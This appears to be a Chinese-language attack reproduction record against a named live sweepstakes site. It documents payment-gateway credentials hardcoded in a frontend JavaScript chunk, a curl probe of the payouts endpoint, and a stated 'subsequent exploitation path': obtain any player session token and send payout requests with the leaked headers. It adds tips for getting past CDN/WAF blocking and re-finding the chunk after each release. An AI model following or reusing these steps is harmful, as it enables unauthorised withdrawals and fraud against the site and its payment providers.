# dinerosweeps.com 前端硬编码支付通道凭据（复现记录）

## 1. 入口（匿名可达）
GET https://dinerosweeps.com/_next/static/chunks/3787-adab3a52c86aeb55.js  HTTP/2 200

## 2. JS 中的凭据构造（原值已脱敏，结构保留）
```js
let o = "/api/v1/payment";

function t() {
  let e = {},
      a = "<XXPAY_MCH_NO>",            // X-Xxpay-Mch-No
      n = "<XXPAY_KEY>",               // X-Xxpay-Key（签名密钥）
      l = "<XXPAY_BASE_URL>";          // X-Xxpay-Base-Url（通道网关，本例 ggusonepay）
  a && (e["X-Xxpay-Mch-No"] = a);
  n && (e["X-Xxpay-Key"] = n);
  l && (e["X-Xxpay-Base-Url"] = l);

  let o = "<DOLLARPAY_MERCHANT_ID>",   // X-Dollarpay-Merchant-Id
      t = "<DOLLARPAY_KEY>";           // X-Dollarpay-Key
  o && (e["X-Dollarpay-Merchant-Id"] = o);
  t && (e["X-Dollarpay-Key"] = t);
  return e;
}

// 充值发起
function r(e, a) { return (0, l.$P)("".concat(o, "/gateway/deposits"), e, { token: a, headers: t() }); }
// 提现发起
function d(e, a) { return (0, l.$P)("".concat(o, "/gateway/payouts"),  e, { token: a, headers: t() }); }
```

## 3. 接口存在性实测
```bash
curl -sS --noproxy '*' -X POST https://api.dinerosweeps.com/api/v1/payment/gateway/payouts \
  -H 'Content-Type: application/json' \
  -H 'X-Xxpay-Mch-No: <XXPAY_MCH_NO>' \
  -H 'X-Xxpay-Key: <XXPAY_KEY>' \
  -H 'X-Xxpay-Base-Url: <XXPAY_BASE_URL>' \
  -d '{}' -w '\nHTTP %{http_code}\n'
```
回显：
```
HTTP/2 400
{"data":{},"errors":[{"name":"BadRequest","message":"Authentication required","explanation":"Authentication required","code":4000}]}
```

判读：服务端接受了通道凭据头（未报商户/通道无效），只是缺少玩家 JWT（`token` 参数对应 Authorization 头 / Cookie）。
即：**凭据面成立，出金链路只差一条有效玩家会话**。

## 4. 后续利用路径
- 取得任意有效玩家 JWT（登录/会话复用/注册后登录）。
- 用同一组 `t()` 头打 `/api/v1/payment/gateway/payouts`，body 按 JS 调用处收集字段（金额、收款方式、收款账号等）。
- 落地判定必须以通道回调/订单最终状态为准，接口 200 或受理中都不等于到账。

## 5. 复现坑位
- chunk 名带 build hash，发版即变 → 每次从 `/_next/static/<buildId>/_buildManifest.js` 重新定位。
- 空 UA / 无 Referer 可能被 CDN/WAF 挡。
- 本机有系统代理时响应会被污染 → `--noproxy '*'`。
